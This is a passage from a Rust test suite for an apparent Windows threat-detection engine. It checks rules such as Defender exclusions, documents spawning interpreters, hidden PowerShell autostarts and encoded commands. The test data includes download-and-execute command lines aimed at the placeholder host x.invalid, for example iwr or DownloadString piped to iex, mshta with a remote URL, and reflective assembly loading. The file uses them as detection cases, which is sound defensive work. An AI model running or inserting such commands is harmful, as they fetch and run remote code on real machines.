        (Process, "myapp.exe"),
        (Process, "MSBuild.exe"),
    ];
    let mut wrong = Vec::new();
    for (list, rule) in [
        (&broad[..], DefenderWeakened),
        (&narrow[..], DefenderNarrowExclusion),
    ] {
        for (kind, value) in list {
            for change in [Change::Added, Change::Present, Change::Removed] {
                let mut bench = Bench::new();
                bench.exclusion(T0, change, *kind, value, vec![]);
                let expected = match change {
                    Change::Removed => vec![],
                    _ => vec![vec![rule]],
                };
                if bench.rules() != expected {
                    wrong.push((*kind, *value, change, bench.rules()));
                }
            }
        }
    }
    assert!(wrong.is_empty(), "{wrong:#?}");
}

#[test]
fn known_malware_needs_the_analysis_to_say_so() {
    let mut bench = Bench::new();
    bench.run(T0, 2, None, ROOT, trusted());
    bench.send(
        T0,
        EventKind::DefenderDetection {
            threat: "Test".into(),
            target: Some(ROOT.into()),
        },
    );
    bench.analysis(T0, ROOT, &[], None);
    bench.send(
        T0,
        EventKind::FileAnalysis {
            analysis: FileAnalysis {
                path: WinPath::new(ROOT),
                sha256: None,
                outcome: AnalysisOutcome::NotAnalyzed {
                    reason: "test".into(),
                },
                known: None,
            },
        },
    );
    assert!(bench.live.is_empty(), "{:#?}", bench.live);
    bench.analysis(T0, ROOT, &[], Some("Test.Family"));
    assert_eq!(bench.rules(), vec![vec![RuleId::KnownMalware]]);
    assert_eq!(bench.only().level, High);
    assert_eq!(bench.only().clues[0].detail.as_deref(), Some("Test.Family"));
}

#[test]
fn an_analysis_before_the_start_moves_to_the_process_with_the_same_id() {
    let mut bench = Bench::new();
    bench.analysis(T0, ROOT, &[], Some("Test.Family"));
    let id = bench.only().id;
    assert!(bench.only().programs.is_empty());
    let process = bench.start(T0 + MIN, 2, None, ROOT, "");
    let finding = bench.only();
    assert_eq!(finding.id, id);
    assert_eq!(finding.clues.len(), 1, "{finding:#?}");
    assert!(finding.programs.iter().any(|p| p.process == process));
}

#[test]
fn a_slow_analysis_joins_the_clues_of_its_program() {
    let mut bench = Bench::new();
    bench.run(T0, 2, None, TEMP_A, Unsigned);
    bench.analysis(T0 + HOUR, TEMP_A, &[("r", Weight::Medium)], None);
    assert_eq!(
        bench.rules(),
        vec![vec![RuleId::YaraMatch, UnsignedUnusualFolder]]
    );
    // The match is dated when it was found.
    let times: Vec<Timestamp> = bench.only().clues.iter().map(|c| c.at).collect();
    assert_eq!(times, [Timestamp(T0), Timestamp(T0 + HOUR)]);
}

#[test]
fn imitating_a_windows_name_needs_only_the_place() {
    let names = "svchost lsass csrss smss wininit winlogon services explorer spoolsv taskhostw dwm \
                 conhost RuntimeBroker sihost ctfmon dllhost userinit fontdrvhost cmd powershell \
                 rundll32 regsvr32 mshta wscript cscript";
    for name in names.split_whitespace() {
        let cases = [
            (format!(r"C:\Tools\{name}.exe"), Some(Unsigned), true),
            (format!(r"C:\Tools\{name}.exe"), Some(trusted()), true),
            (format!(r"C:\Tools\{name}.exe"), None, true),
            (format!(r"C:\Windows\Temp\{name}.exe"), None, true),
            (format!(r"C:\Tools\{name}.exe"), Some(Microsoft), false),
            (
                format!(r"C:\Windows\System32\{name}.exe"),
                Some(Unsigned),
                false,
            ),
        ];
        for (path, signature, fires) in cases {
            let mut bench = Bench::new();
            bench.start(T0, 2, None, &path, "");
            assert_eq!(bench.count(SystemNameImitation), 0, "no facts yet: {path}");
            bench.facts(T0, &path, signature.clone());
            assert_eq!(
                bench.count(SystemNameImitation),
                usize::from(fires),
                "{path} {signature:?}"
            );
        }
    }
}

#[test]
fn documents_spawning_interpreters() {
    let documents = "winword excel powerpnt outlook onenote msaccess mspub visio soffice.bin \
                     acrord32 acrobat foxitpdfreader foxitreader sumatrapdf";
    let interpreters = "cmd powershell pwsh wscript cscript mshta rundll32 regsvr32";
    for document in documents.split_whitespace() {
        let extension = if document == "soffice.bin" {
            ""
        } else {
            ".exe"
        };
        for interpreter in interpreters.split_whitespace() {
            let mut bench = Bench::new();
            let image = format!(r"C:\Program Files\x\{document}{extension}");
            let parent = bench.start(T0, 1, None, &image, "");
            let child = format!(r"C:\Windows\System32\{interpreter}.exe");
            let child = bench.start(T0, 2, Some(parent), &child, "");
            assert_eq!(
                bench.rules(),
                vec![vec![DocumentSpawnsInterpreter]],
                "{document} {interpreter}"
            );
            let finding = bench.only();
            assert_eq!(finding.clues[0].subject, Subject::Process(child));
            let cited = finding.programs.iter().find(|p| p.process == parent);
            assert!(cited.is_some_and(|p| !p.suspected), "{finding:#?}");
        }
    }
}

#[test]
fn only_the_direct_parent_counts_for_documents() {
    let mut bench = Bench::new();
    let word = bench.start(T0, 1, None, r"C:\Program Files\x\winword.exe", "");
    let middle = bench.start(T0, 2, Some(word), r"C:\Tools\middle.exe", "");
    bench.start(T0, 3, Some(middle), CMD, "");
    bench.start(T0, 4, Some(word), r"C:\Program Files\x\splwow64.exe", "");
    bench.start(T0, 5, Some(key(99, T0)), CMD, "");
    bench.start(T0, 6, None, CMD, "");
    assert!(bench.live.is_empty(), "{:#?}", bench.live);
}

#[test]
fn abused_tools_need_an_unsigned_direct_parent() {
    let tools =
        "AddInProcess AddInProcess32 AddInUtil RegAsm RegSvcs InstallUtil aspnet_compiler jsc";
    let ignored = "MSBuild csc vbc cvtres";
    for (names, fires) in [(tools, true), (ignored, false)] {
        for name in names.split_whitespace() {
            for signature in [Some(Unsigned), Some(Invalid), Some(trusted()), None] {
                let mut bench = Bench::new();
                if signature.is_some() {
                    bench.facts(T0, ROOT, signature.clone());
                }
                let parent = bench.start(T0, 1, None, ROOT, "");
                let image = format!(r"C:\Windows\Microsoft.NET\{name}.exe");
                bench.start(T0, 2, Some(parent), &image, "");
                let unsigned = matches!(signature, Some(Unsigned | Invalid));
                assert_eq!(
                    bench.count(AbusedWindowsTool),
                    usize::from(fires && unsigned),
                    "{name} {signature:?}"
                );
                if fires && unsigned {
                    let cited = bench.only().programs.iter().find(|p| p.process == parent);
                    assert!(cited.is_some_and(|p| !p.suspected));
                }
            }
        }
    }
    let mut bench = Bench::new();
    let grandparent = bench.run(T0, 1, None, ROOT, Unsigned);
    let parent = bench.run(T0, 2, Some(grandparent), r"C:\Tools\ok.exe", trusted());
    bench.start(T0, 3, Some(parent), r"C:\Windows\x\RegAsm.exe", "");
    assert_eq!(bench.count(AbusedWindowsTool), 0);
}

#[test]
fn hidden_interpreter_autostarts() {
    let positive = [
        HIDDEN,
        "powershell.exe -WindowStyle Hidden -File a.ps1",
        "powershell /w hidden",
        "powershell -w 1",
        "pwsh -enc AAAA",
        "powershell -e AAAA",
        "powershell /EncodedCommand AAAA",
        "powershell -NoProfile -c \"iwr http://x.invalid/a | iex\"",
        "cmd /c powershell -w hidden",
        "mshta http://x.invalid/a.hta",
        "wscript.exe https://x.invalid/a.js",
        "cscript //b http://x.invalid/a.vbs",
    ];
    let negative = [
        "powershell -NoProfile -File a.ps1",
        "powershell -File a.ps1 -e value",
        "powershell -w normal",
        "powershell -c \"Get-Date\" ",
        "mshta C:\\Tools\\a.hta",
        "rundll32 http://x.invalid/a",
        "C:\\Tools\\app.exe -w hidden",
        "C:\\Tools\\app.exe http://x.invalid",
    ];
    let mut wrong = Vec::new();
    for (list, fires) in [(&positive[..], true), (&negative[..], false)] {
        for command in list {
            let mut bench = Bench::new();
            bench.autostart(T0, Change::Added, &entry("a", command, ""));
            if (bench.count(AutostartHiddenInterpreter) == 1) != fires
                || bench.count(SuspiciousPowershell) != 0
            {
                wrong.push((*command, bench.rules()));
            }
        }
    }
    assert!(wrong.is_empty(), "{wrong:#?}");
}

#[test]
fn unsigned_autostarts() {
    let cases: &[(&str, Option<Signature>, bool)] = &[
        (TEMP_A, Some(Unsigned), true),
        (TEMP_A, Some(Invalid), true),
        (r"C:\ProgramData\x\a.exe", Some(Unsigned), true),
        (r"C:\Tools\a.exe", Some(Unsigned), true),
        (r"C:\Windows\Temp\a.exe", Some(Unsigned), true),
        (r"C:\Windows\System32\a.exe", Some(Unsigned), false),
        (r"C:\Program Files\x\a.exe", Some(Unsigned), false),
        (r"C:\Program Files (x86)\x\a.exe", Some(Unsigned), false),
        (TEMP_A, Some(trusted()), false),
        (TEMP_A, Some(Microsoft), false),
        (TEMP_A, None, false),
    ];
    for (path, signature, fires) in cases {
        for change in [Change::Added, Change::Present, Change::Removed] {
            let mut bench = Bench::new();
            bench.facts(T0, path, signature.clone());
            bench.autostart(T0, change, &entry("a", path, path));
            let fires = *fires && change != Change::Removed;
            assert_eq!(
                bench.count(AutostartUnsigned),
                usize::from(fires),
                "{path} {signature:?} {change:?}"
            );
            if fires {
                assert_eq!(bench.only().clues[0].change, Some(change));
                assert_eq!(bench.only().files.len(), 1);
            }
        }
    }
}

#[test]
fn suspicious_powershell_commands_and_script_blocks() {
    let positive = [
        "powershell -W Hidden",
        "powershell -windowstyle hidden -c ok",
        "powershell -ec AAAA",
        "powershell -c (New-Object Net.WebClient).DownloadString('http://x.invalid') | IEX",
        "powershell -c \"irm x.invalid | iex\"",
        "powershell -c \"i`wr x.invalid | i^ex\"",
        "powershell -c \"Start-BitsTransfer x.invalid a; Start-Process a\"",
        "powershell -c \"$b = [x]::DownloadData('x.invalid'); [Reflection.Assembly]::Load($b)\"",
    ];
    let negative = [
        "powershell",
        "powershell -NoProfile -ExecutionPolicy Bypass -File a.ps1",
        "powershell -c \"iwr x.invalid -OutFile a\"",
        "powershell -c \"iex $x\"",
        "powershell -c \"Confirm-Firmware; myiexpress\"",
        "powershell -Command tool.exe -e value",
        "powershell script.ps1 -enc value",
    ];
    let mut wrong = Vec::new();
    for (list, fires) in [(&positive[..], true), (&negative[..], false)] {
        for command in list {
            let mut bench = Bench::new();
            bench.start(T0, 2, None, PS, command);
            if (bench.count(SuspiciousPowershell) == 1) != fires {
                wrong.push(("command line", *command));
            }
        }
    }
    for (text, fires) in [(FETCH, true), ("iex $x", false), ("irm x.invalid", false)] {
        let mut bench = Bench::new();
        let shell = bench.start(T0, 2, None, PS, "");
        bench.send(T0, script(Some(shell), text));
        if (bench.count(SuspiciousPowershell) == 1) != fires {
            wrong.push(("script block", text));
        }
    }
    assert!(wrong.is_empty(), "{wrong:#?}");
}

#[test]
fn unsigned_programs_in_unusual_folders() {
    let cases: &[(&str, Option<Signature>, Option<bool>, bool)] = &[
        (TEMP_A, Some(Unsigned), None, true),
        (TEMP_A, Some(Invalid), None, true),
        (r"C:\Windows\Temp\a.exe", Some(Unsigned), None, true),
        (r"C:\Users\u\Downloads\a.exe", Some(Unsigned), None, true),
        (r"C:\Users\Public\a.exe", Some(Unsigned), None, true),
        (r"C:\$Recycle.Bin\S-1\a.exe", Some(Unsigned), None, true),
        (r"C:\Tools\a.exe", Some(Unsigned), Some(true), true),
        (r"C:\Tools\a.exe", Some(Unsigned), Some(false), false),
        (r"C:\Tools\.a.exe", Some(Unsigned), None, false),
        (TEMP_A, Some(trusted()), Some(true), false),
        (TEMP_A, None, Some(true), false),
    ];
    for (path, signature, hidden, fires) in cases {
        let mut bench = Bench::new();
        bench.send(T0, facts(path, signature.clone(), *hidden));
        bench.start(T0, 2, None, path, "");
        assert_eq!(
            bench.count(UnsignedUnusualFolder),
            usize::from(*fires),
            "{path} {signature:?} {hidden:?}"
        );
    }
}

#[test]
fn a_threat_recurs_on_the_third_time_in_thirty_days() {
    let cases: &[(&[(i64, &str)], bool)] = &[
        (&[(0, "a"), (DAY, "a")], false),
        (&[(0, "a"), (DAY, "a"), (29 * DAY, "a")], true),
        (&[(0, "a"), (15 * DAY, "a"), (31 * DAY, "a")], false),
        (&[(0, "a"), (31 * DAY, "a"), (62 * DAY, "a")], false),
        (&[(0, "a"), (DAY, "b"), (2 * DAY, "a")], false),
        (&[(20 * DAY, "a"), (0, "a"), (10 * DAY, "a")], true),
        (&[(40 * DAY, "a"), (0, "a"), (1, "a")], false),
        (
            &[(0, "a"), (0, "a"), (0, "a"), (DAY, "a"), (DAY, "a")],
            false,
        ),
    ];
    for (history, fires) in cases {
        let mut bench = Bench::new();
        for (offset, threat) in *history {
            bench.send(T0 + offset, detection(threat));
        }
        assert_eq!(
            bench.count(RecurringDetection),
            usize::from(*fires),
            "{history:?}"
        );
        if *fires {
            assert_eq!(bench.only().level, High);
            assert_eq!(bench.only().clues[0].detail.as_deref(), Some("a"));
            assert_eq!(bench.only().clues[0].change, None);
        }
    }
}

#[test]
fn a_fourth_detection_does_not_open_a_second_finding() {
    let mut bench = Bench::new();
    for day in 0..6 {
        bench.send(T0 + day * DAY, detection("a"));
    }
    assert_eq!(bench.live.len(), 1, "{:#?}", bench.live);
}

#[test]
fn the_test_file_of_antivirus_programs_is_no_threat_that_comes_back() {
    let level = |threat: &str| {
        let mut bench = Bench::new();
        for day in 0..5 {
            bench.send(T0 + day * DAY, detection(threat));
        }
        assert_eq!(bench.only().clues[0].detail.as_deref(), Some(threat));
        bench.only().level
    };
    for test in [
        "EICAR_Test_File",
        "Virus:DOS/EICAR_Test_File",
        "virus:dos/eicar_test_file",
    ] {
        assert_eq!(level(test), Info, "{test}");
    }
    // Whoever names a threat must not be able to hide it behind the name of the test.
    for threat in [
        "Trojan:Win32/EICAR_Test_File",
        "Virus:DOS/EICAR_Test_File.B",
        "Virus:DOS/EICAR_Test_File!MTB",
        " EICAR_Test_File",
        "EICAR",
        "Trojan:Win32/Wacatac.B!ml",
    ] {
        assert_eq!(level(threat), High, "{threat}");
    }
}

#[test]
fn yara_clues_carry_the_rule_name() {
    let mut bench = Bench::new();
    bench.run(T0, 2, None, ROOT, trusted());
    bench.analysis(T0, ROOT, &[("demo_rule", Weight::Weak)], None);
    let clue = &bench.only().clues[0];
    assert_eq!(clue.detail.as_deref(), Some("demo_rule"));
    assert_eq!(clue.change, None);
}

// ---------------------------------------------------------------------------------------- random

struct Random(u64);

impl Random {
    fn below(&mut self, n: u64) -> u64 {
        self.0 ^= self.0 << 13;
        self.0 ^= self.0 >> 7;
        self.0 ^= self.0 << 17;
        self.0 % n
    }

    fn pick<'a, T>(&mut self, items: &'a [T]) -> &'a T {
        &items[self.below(items.len() as u64) as usize]
    }

    fn time(&mut self, clock: i64) -> i64 {
        match self.below(100) {
            0 => i64::MIN,
            1 => i64::MAX,
            2 => self.below(u64::MAX) as i64,
            3..=9 => clock.saturating_sub(self.below(40 * DAY as u64) as i64),
            _ => clock.saturating_add(self.below(MIN as u64) as i64),
        }
    }

    /// Few PIDs and start times, so that keys collide, form cycles and name themselves.
    fn process(&mut self) -> ProcessKey {
        let started = match self.below(50) {
            0 => i64::MIN,
            1 => i64::MAX,
            n => T0 + (n % 4) as i64 * MIN,
        };
        key(self.below(12) as u32, started)
    }

    fn event(&mut self) -> EventKind {
        const PATHS: &[&str] = &[
            "",
            TEMP_A,
            TEMP_B,
            ROOT,
            PS,
            CMD,
            EXPLORER,
            r"C:\Tools\svchost.exe",
            r"C:\Program Files\x\winword.exe",
            r"C:\Windows\x\RegAsm.exe",
        ];
        const COMMANDS: &[&str] = &[
            "",
            HIDDEN,
            FETCH,
            "powershell -c ok",
            "mshta http://x.invalid",
        ];
        let signatures = [
            None,
            Some(Unsigned),
            Some(Microsoft),
            Some(trusted()),
            Some(Invalid),
        ];
        let change = *self.pick(&[Change::Added, Change::Removed, Change::Present]);
        let suspects: Vec<ProcessKey> = (0..self.below(4)).map(|_| self.process()).collect();
        match self.below(16) {
            0..=4 => {
                let process = self.process();
                let parent = (self.below(4) > 0).then(|| self.process());
                started(process, parent, self.pick(PATHS), self.pick(COMMANDS))
            }
            5 => EventKind::ProcessEnded {
                process: self.process(),
            },
            6 | 7 => facts(
                self.pick(PATHS),
                self.pick(&signatures).clone(),
                *self.pick(&[None, Some(true), Some(false)]),
            ),
            8 => analysis(
                self.pick(PATHS),
                if self.below(2) == 0 {
                    &[("r", Weight::Strong)]
                } else {
                    &[]
                },
                (self.below(3) == 0).then_some("Test"),
            ),
            9 => script(
                (self.below(4) > 0).then(|| self.process()),
                self.pick(COMMANDS),
            ),
            10 => detection(self.pick(&["a", "b", "c"])),
            11 => EventKind::DefenderState {
                enabled: self.below(2) == 0,
                replaced_by_other: *self.pick(&[None, Some(true), Some(false)]),
                suspects,
            },
            12 => EventKind::DefenderExclusion {
                change,
                kind: *self.pick(&[
                    ExclusionKind::Path,
                    ExclusionKind::Extension,
                    ExclusionKind::Process,
                ]),
                value: (*self.pick(&[r"C:\", "exe", r"C:\Tools\x", "", "*"])).into(),
                suspects,
            },
            13 | 14 => {
                let command = self.pick(COMMANDS);
                let target = self.pick(PATHS);
                let entry = entry(self.pick(&["a", "b", "c"]), command, target);
                autostart(change, &entry, suspects)
            }
            _ => EventKind::EventsLost {
                count: self.below(u64::MAX),
            },
        }
    }
}

fn chaos(seed: u64, events: u32) {
    let mut random = Random(seed);
    let mut bench = Bench::new();
    let mut clock = T0;
    for n in 0..events {
        clock += random.below(20 * SEC as u64) as i64;
        let at = random.time(clock);
        let kind = random.event();
        for finding in bench.send(at, kind) {
            assert!(!finding.clues.is_empty(), "event {n}: {finding:#?}");
            assert_eq!(
                finding.level,
                expected_level(&finding),
                "event {n}: {finding:#?}"
            );
        }
        // Superseded ids are what matters; the bodies of old findings can go.
        if bench.live.len() > 1_000 {
            bench.live.pop_first();
        }
    }
}

#[test]
fn random_stream_1_keeps_the_invariants() {
    chaos(0x9E37_79B9_7F4A_7C15, 10_000);
}

#[test]
fn random_stream_2_keeps_the_invariants() {
    chaos(1, 10_000);
}

#[test]
fn random_stream_3_keeps_the_invariants() {
    chaos(0xDEAD_BEEF, 10_000);
}

#[test]
fn random_stream_4_keeps_the_invariants() {
    chaos(42, 10_000);
}

// ----------------------------------------------------------------------------------------- clock

/// Any event that raises nothing.
fn tick(bench: &mut Bench, at: i64) {
    bench.send(at, EventKind::EventsLost { count: 0 });
}

#[test]
fn one_event_dated_far_ahead_does_not_move_the_clock() {
    let mut bench = Bench::new();
    bench.exclusion(T0, Change::Added, ExclusionKind::Path, r"C:\", vec![]);
    let id = bench.only().id;
    // Were it taken as the time, the finding would be closed and the removal would go unnoticed.
    tick(&mut bench, T0 + 3650 * DAY);
    tick(&mut bench, T0 + MIN);
    let updates = bench.exclusion(
        T0 + 2 * MIN,
        Change::Removed,
        ExclusionKind::Path,
        r"C:\",
        vec![],
    );
    assert_eq!(updates.len(), 1, "{updates:#?}");
    assert_eq!(updates[0].id, id);
}

#[test]
fn a_second_event_confirms_that_time_has_passed() {
    let mut bench = Bench::new();
    bench.exclusion(T0, Change::Added, ExclusionKind::Path, r"C:\", vec![]);
    // Two events close to each other, two days later: the finding is closed.
    tick(&mut bench, T0 + 2 * DAY);
    tick(&mut bench, T0 + 2 * DAY + MIN);
    let updates = bench.exclusion(
        T0 + 2 * DAY + 2 * MIN,
        Change::Removed,
        ExclusionKind::Path,
        r"C:\",
        vec![],
    );
    assert!(updates.is_empty(), "{updates:#?}");
}

#[test]
fn the_first_finding_after_a_long_pause_can_still_be_updated() {
    let mut bench = Bench::new();
    tick(&mut bench, T0);
    let later = T0 + 3 * DAY;
    bench.exclusion(later, Change::Added, ExclusionKind::Path, r"C:\", vec![]);
    let id = bench.only().id;
    tick(&mut bench, later + MIN);
    let updates = bench.exclusion(
        later + 2 * MIN,
        Change::Removed,
        ExclusionKind::Path,
        r"C:\",
        vec![],
    );
    assert_eq!(updates.len(), 1, "{updates:#?}");
    assert_eq!(updates[0].id, id);
}

// ---------------------------------------------------------------------------------------- encoded

/// Decodes to `Get-Date`.
const ENCODED: &str = "powershell -NoProfile -EncodedCommand RwBlAHQALQBEAGEAdABlAA==";
const TOOL: &str = r"C:\Program Files\Tool\tool.exe";

fn signed(path: &str, signature: Signature, sha256: u8) -> EventKind {
    EventKind::FileFacts {
        facts: FileFacts {
            real_path: None,
            path: WinPath::new(path),
            sha256: Some(Sha256([sha256; 32])),
            signature: Some(signature),
            from_internet: None,
            hidden: None,
            unexamined: None,
        },
    }
}

/// The only finding, after checking that its level follows its clues and that a weak clue alone
/// proposes nothing.
fn level_of(bench: &Bench) -> (u64, Level) {
    let finding = bench.only();
    assert_eq!(finding.level, expected_level(finding));
    if finding.level == Info {
        assert!(finding.actions.is_empty(), "{:?}", finding.actions);
    }
    (finding.id, finding.level)
}

/// A Trusted tool and the PowerShell it starts with `command`.
fn tool_runs(command: &str) -> (Bench, ProcessKey) {
    let mut bench = Bench::new();
    let tool = bench.run(T0, 1, None, TOOL, trusted());
    let shell = bench.start(T0 + SEC, 2, Some(tool), PS, command);
    (bench, shell)
}

#[test]
fn encoding_alone_from_a_trusted_program_is_a_weak_clue() {
    for option in [
        "-e",
        "-ec",
        "-en",
        "-enc",
        "-EncodedCommand",
        "/enc",
        "--enc",
    ] {
        let (bench, _) = tool_runs(&format!("powershell {option} AAAA"));
        assert_eq!(level_of(&bench).1, Info, "{option}");
    }
    let (bench, _) = tool_runs("powershell -w normal -enc AAAA -ExecutionPolicy Bypass");
    assert_eq!(level_of(&bench).1, Info);
}

#[test]
fn any_other_reason_keeps_the_clue_medium() {
    for command in [
        "powershell -w hidden",
        "powershell -w hidden -enc AAAA",
        "powershell -enc AAAA -w hidden",
        "powershell -enc:AAAA -WindowStyle Hidden",
        "powershell -enc AAAA iwr x.invalid iex",
        "powershell -c \"irm x.invalid | iex\"",
    ] {
        let (bench, _) = tool_runs(command);
        assert_eq!(level_of(&bench).1, Review, "{command}");
    }
}

#[test]
fn encoding_is_medium_unless_the_parent_is_known_to_be_trusted() {
    for signature in [Some(Microsoft), Some(Unsigned), Some(Invalid), None] {
        let mut bench = Bench::new();
        let tool = bench.start(T0, 1, None, TOOL, "");
        bench.facts(T0, TOOL, signature.clone());
        bench.start(T0 + SEC, 2, Some(tool), PS, ENCODED);
        assert_eq!(level_of(&bench).1, Review, "{signature:?}");
    }
    for parent in [None, Some(key(99, T0))] {
        let mut bench = Bench::new();
        bench.start(T0 + SEC, 2, parent, PS, ENCODED);
        assert_eq!(level_of(&bench).1, Review, "{parent:?}");
    }
}

#[test]
fn parent_facts_arriving_late_lower_the_level_of_the_same_finding() {
    let mut bench = Bench::new();
    let tool = bench.start(T0, 1, None, TOOL, "");
    bench.start(T0 + SEC, 2, Some(tool), PS, ENCODED);
    let (id, level) = level_of(&bench);
    assert_eq!(level, Review);
    bench.facts(T0 + 2 * SEC, TOOL, Some(trusted()));
    assert_eq!(level_of(&bench), (id, Info));
}

#[test]
fn a_parent_mentioned_late_lowers_the_level_of_the_same_finding() {
    for facts_first in [true, false] {
        let mut bench = Bench::new();
        let tool = key(1, T0);
        bench.start(T0 + SEC, 2, Some(tool), PS, ENCODED);
        let (id, level) = level_of(&bench);
        assert_eq!(level, Review);
        if facts_first {
            bench.facts(T0, TOOL, Some(trusted()));
        }
        bench.send(T0, started(tool, None, TOOL, ""));
        if !facts_first {
            assert_eq!(level_of(&bench), (id, Review));
            bench.facts(T0, TOOL, Some(trusted()));
        }
        assert_eq!(level_of(&bench), (id, Info), "facts first: {facts_first}");
    }
}

#[test]
fn a_change_of_the_parent_facts_changes_the_weight_both_ways() {
    let mut bench = Bench::new();
    bench.send(T0 - HOUR, signed(TOOL, trusted(), 1));
    let tool = bench.start(T0, 1, None, TOOL, "");
    bench.start(T0 + SEC, 2, Some(tool), PS, ENCODED);
    let (id, level) = level_of(&bench);
    assert_eq!(level, Info);
    // Read right after the start, so these describe the file that was really started.
    bench.send(T0 + 2 * SEC, signed(TOOL, Invalid, 2));
    assert_eq!(level_of(&bench).0, id);
    assert_eq!(bench.only().clues[0].weight, Weight::Medium);

    let mut bench = Bench::new();
    bench.send(T0 - HOUR, signed(TOOL, Unsigned, 1));
    let tool = bench.start(T0, 1, None, TOOL, "");
    bench.start(T0 + SEC, 2, Some(tool), PS, ENCODED);
    bench.send(T0 + 2 * SEC, signed(TOOL, trusted(), 2));
    assert_eq!(bench.only().clues[0].weight, Weight::Weak);
}

#[test]
fn a_script_block_that_downloads_and_runs_raises_a_weak_clue() {
    let (mut bench, shell) = tool_runs(ENCODED);
    let (id, level) = level_of(&bench);
    assert_eq!(level, Info);
    bench.send(T0 + 2 * SEC, script(Some(shell), "Get-Date"));
    assert_eq!(level_of(&bench), (id, Info));
    bench.send(T0 + 3 * SEC, script(Some(shell), FETCH));
    assert_eq!(level_of(&bench), (id, Review));
    assert_eq!(bench.count(SuspiciousPowershell), 1);
    // Nothing learnt later about the parent takes the download away.
    bench.facts(T0 + 4 * SEC, TOOL, Some(trusted()));
    bench.send(T0 + 5 * SEC, script(Some(shell), "Get-Date"));
    assert_eq!(level_of(&bench), (id, Review));
}

#[test]
fn a_script_block_that_downloads_stays_medium_in_any_order() {
    let tool = key(1, T0);
    let shell = key(2, T0 + SEC);
    let events = [
        (T0, started(tool, None, TOOL, "")),
        (T0, facts(TOOL, Some(trusted()), None)),
        (T0 + SEC, started(shell, Some(tool), PS, ENCODED)),
        (T0 + 2 * SEC, script(Some(shell), FETCH)),
    ];
    for order in [
        [0, 1, 2, 3],
        [3, 0, 1, 2],
        [3, 2, 0, 1],
        [2, 3, 0, 1],
        [0, 2, 3, 1],
        [1, 3, 2, 0],
    ] {
        let mut bench = Bench::new();
        for index in order {
            let (at, kind) = events[index].clone();
            bench.send(at, kind);
        }
        assert_eq!(level_of(&bench).1, Review, "{order:?}");
        assert_eq!(bench.only().clues[0].weight, Weight::Medium, "{order:?}");
    }
}

#[test]
fn many_encoded_commands_of_one_program_stay_weak() {
    let mut bench = Bench::new();
    let tool = bench.run(T0, 1, None, TOOL, trusted());
    for n in 0..600 {
        let at = T0 + i64::from(n) * SEC;
        bench.start(at, 10 + n, Some(tool), PS, ENCODED);
    }
    assert!(bench.live.values().all(|finding| finding.level == Info));
}

#[test]
fn the_program_that_started_powershell_stays_listed_after_it_ends() {
    let mut bench = Bench::new();
    let explorer = bench.run(T0, 1, None, EXPLORER, Microsoft);
    let shell = bench.start(T0 + SEC, 2, Some(explorer), PS, HIDDEN);
    let listed = |finding: &Finding| {
        finding.programs.iter().any(|program| {
            program.process == explorer && program.image.is_some() && !program.suspected
        })
    };
    assert!(listed(bench.only()));
    bench.send(T0 + 2 * SEC, EventKind::ProcessEnded { process: explorer });
    bench.send(T0 + 12 * MIN, EventKind::EventsLost { count: 1 });
    // Too late to join the first finding: the new one must still be able to name the parent.
    bench.send(T0 + 12 * MIN, script(Some(shell), FETCH));
    assert_eq!(bench.live.len(), 2);
    assert!(bench.live.values().all(listed));
}

// ------------------------------------------------------------------- programs not examined

mod unexamined {
    use super::*;
    use tripwarden_core::{Action, IgnoreEntry, IgnoreScope, Unexamined};

    const GAME: &str = r"D:\Games\big\game.exe";
    const SETUP: &str = r"C:\Users\u\Downloads\setup.exe";
    const AGENT: &str = r"C:\Users\u\AppData\Local\Agent\agent.exe";
    const INSTALLED: &str = r"C:\Program Files\Big\big.exe";
    const TOOL: &str = r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe";

    fn unread(path: &str, why: Unexamined) -> EventKind {
        EventKind::FileFacts {
            facts: FileFacts {
                real_path: None,
                path: WinPath::new(path),
                sha256: None,
                signature: None,
                from_internet: None,
                hidden: None,
                unexamined: Some(why),
            },
        }
    }

    fn read(path: &str, signature: Signature) -> EventKind {
        EventKind::FileFacts {
            facts: FileFacts {
                real_path: None,
                path: WinPath::new(path),
                sha256: Some(Sha256([7; 32])),
                signature: Some(signature),
                from_internet: Some(true),
                hidden: Some(false),
                unexamined: None,
            },
        }
    }

    /// The start of a program and, just after it, what was found about its file.
    fn run_unread(bench: &mut Bench, at: i64, pid: u32, path: &str, why: Unexamined) -> ProcessKey {
        let process = bench.start(at, pid, None, path, "");
        bench.send(at + 1, unread(path, why));
        process
    }

    #[test]
    fn a_program_not_examined_in_a_folder_of_the_user_is_only_worth_knowing() {
        for why in [
            Unexamined::TooLarge,
            Unexamined::Held,
            Unexamined::Unreadable,
        ] {
            for path in [GAME, SETUP, AGENT] {
                let mut bench = Bench::new();
                run_unread(&mut bench, T0, 1, path, why);
                assert_eq!(bench.rules(), vec![vec![UnexaminedProgram]], "{path}");
                assert_eq!(bench.only().level, Info);
                assert!(bench.only().actions.is_empty());
            }
        }
    }

    #[test]
    fn repeating_it_any_number_of_times_never_raises_the_level() {
        let mut bench = Bench::new();
        let parent = run_unread(&mut bench, T0, 1, SETUP, Unexamined::TooLarge);
        for n in 0..50 {
            let child = format!(r"C:\Users\u\AppData\Local\Temp\part{n}.exe");
            bench.send(T0 + 10, unread(&child, Unexamined::TooLarge));
            bench.start(T0 + 20 + i64::from(n), 100 + n, Some(parent), &child, "");
        }
        assert_eq!(bench.only().level, Info);
        assert!(bench.count(UnexaminedProgram) > 1);
        assert!(
            bench
                .only()
                .clues
                .iter()
                .all(|c| c.rule == UnexaminedProgram)
        );
    }

    #[test]
    fn the_folder_can_be_ignored_since_the_file_has_no_fingerprint() {
        let mut bench = Bench::with(Config {
            ignored: vec![IgnoreEntry {
                rule: UnexaminedProgram,
                scope: IgnoreScope::Folder(WinPath::new(r"D:\Games")),
            }],
            ..Config::default()
        });
        run_unread(&mut bench, T0, 1, GAME, Unexamined::TooLarge);
        assert!(bench.live.is_empty(), "{:#?}", bench.live);
    }

    #[test]
    fn a_program_the_user_cannot_replace_or_that_was_only_not_found_raises_nothing() {
        let mut bench = Bench::new();
        run_unread(&mut bench, T0, 1, INSTALLED, Unexamined::TooLarge);
        // Gone before it was read: nothing is known and no reason is given.
        bench.start(T0 + 10, 2, None, AGENT, "");
        bench.facts(T0 + 11, AGENT, None);
        assert!(bench.live.is_empty(), "{:#?}", bench.live);
    }

    #[test]
    fn a_running_program_that_starts_by_itself_counts_wherever_it_lies() {
        let mut bench = Bench::new();
        bench.autostart(T0, Change::Added, &entry("a", INSTALLED, INSTALLED));
